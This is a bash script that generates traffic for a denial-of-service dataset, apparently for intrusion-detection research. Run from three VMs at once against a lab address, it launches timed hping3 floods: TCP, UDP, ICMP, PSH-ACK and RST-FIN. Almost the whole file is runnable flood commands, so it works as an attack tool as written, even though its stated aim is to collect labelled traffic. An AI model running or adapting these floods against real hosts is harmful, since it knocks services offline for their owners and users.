#!/bin/bash
# =============================================================================
# dos_topup2.sh — Run on ALL THREE VMs simultaneously
# Topup script — skips SYN_Flood (already sufficient)
# Duration calculated to reach ~30k rows per class
#
# Usage: sudo bash dos_topup2.sh
# Extractor: sudo python3 network_extractor.py dos
# =============================================================================

TARGET="192.168.1.215"
IFACE="eth0"

RED='\033[0;31m'; GREEN='\033[0;32m'; CYAN='\033[0;36m'; NC='\033[0m'
log()  { echo -e "${GREEN}[+]${NC} $1"; }
info() { echo -e "${CYAN}[*]${NC} $1"; }

echo "============================================"
echo "DoS Topup2 — Run on ALL 3 VMs simultaneously"
echo "============================================"
echo "Target: $TARGET"
echo "Rate:   u1500"
echo "SYN_Flood skipped (already sufficient)"
echo "============================================"
echo ""

if ! command -v hping3 &>/dev/null; then
    echo "hping3 not found — install: sudo apt install hping3"
    exit 1
fi

run_attack() {
    local name=$1
    local duration=$2
    local cmd=$3
    info "Starting: $name (${duration}s = $(( duration/60 ))min $(( duration%60 ))s)"
    eval "sudo timeout $duration $cmd -q 2>/dev/null"
    log "$name done"
    echo ""
    info "Break: 120s..."
    sleep 120
}

# TCP Flood — 12 min
run_attack "DoS_TCP_Flood" 720 \
    "hping3 -p 80 -i u1500 $TARGET"

# UDP Flood — 4 min
run_attack "DoS_UDP_Flood" 240 \
    "hping3 --udp -p 80 -i u1500 $TARGET"

# ICMP Flood — 3 min
run_attack "DoS_ICMP_Flood" 180 \
    "hping3 --icmp -i u1500 $TARGET"

# PSH-ACK Flood — 6 min
run_attack "DoS_PSHACK_Flood" 360 \
    "hping3 -PA -p 80 -i u1500 $TARGET"

# RST-FIN Flood — 3 min
run_attack "DoS_RSTFIN_Flood" 180 \
    "hping3 -RF -p 80 -i u1500 $TARGET"

echo "============================================"
echo "All topup attacks complete!"
echo "Total time: ~38 minutes"
echo "============================================"
